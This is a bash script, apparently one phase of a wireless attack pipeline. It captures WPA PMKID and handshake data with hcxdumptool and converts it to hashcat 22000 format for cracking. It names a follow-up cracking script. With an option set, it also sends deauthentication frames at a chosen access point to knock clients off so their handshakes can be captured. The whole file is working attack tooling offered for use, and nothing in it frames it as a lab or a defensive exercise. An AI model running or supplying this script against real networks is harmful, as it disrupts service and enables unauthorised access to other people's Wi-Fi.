#!/usr/bin/env bash
# 02_pmkid_capture.sh — Phase 2A PMKID / handshake capture pipeline.
# Usage: sudo ./02_pmkid_capture.sh <mon_iface> [seconds] [bssid] [channel]
# Set NUDGE=1 to send a light deauth after 20 s when no client traffic appears.
set -euo pipefail

IF=${1:?usage: $0 <mon_iface> [seconds] [bssid] [channel]}
DUR=${2:-180}
BSSID=${3:-}
CH=${4:-}
STAMP=$(date +%Y%m%d-%H%M%S)
OUT=out/pmkid-$STAMP
mkdir -p out

have() { command -v "$1" >/dev/null 2>&1; }
for t in hcxdumptool hcxpcapngtool; do
  have "$t" || { echo "[!] missing $t (apt install hcxdumptool hcxtools)"; exit 1; }
done

[[ -n "$CH" ]] && iw dev "$IF" set channel "$CH" 2>/dev/null || true

NUDGE_PID=""
if [[ "${NUDGE:-0}" == "1" && -n "$BSSID" ]]; then
  have aireplay-ng || echo "[!] aireplay-ng missing; nudge skipped"
  (sleep 20; aireplay-ng -0 5 -a "$BSSID" "$IF" >/dev/null 2>&1 || true) &
  NUDGE_PID=$!
fi

echo "[*] capturing ${DUR}s -> ${OUT}.pcapng"
# hcxdumptool v7 uses -w/--enable_status; v6 used -o.
if hcxdumptool --version 2>&1 | grep -qE '^hcxdumptool (v)?7\.'; then
  timeout "$DUR" hcxdumptool -i "$IF" -w "${OUT}.pcapng" --enable_status=3 || true
else
  timeout "$DUR" hcxdumptool -i "$IF" -o "${OUT}.pcapng" --enable_status=3 || true
fi
[[ -n "$NUDGE_PID" ]] && wait "$NUDGE_PID" 2>/dev/null || true

echo "[*] converting"
hcxpcapngtool -o "${OUT}.22000" -E "${OUT}.essids" "${OUT}.pcapng" || true
LINES=$(wc -l < "${OUT}.22000" 2>/dev/null || echo 0)
echo "[+] hash lines: $LINES"
if [[ "$LINES" -gt 0 ]]; then
  echo "[+] next: ./02b_crack_22000.sh ${OUT}.22000 <wordlist>"
else
  echo "[!] no usable hashes; extend time, pick a populated BSSID, or use NUDGE=1"
fi
ls -l "${OUT}"* 2>/dev/null || true
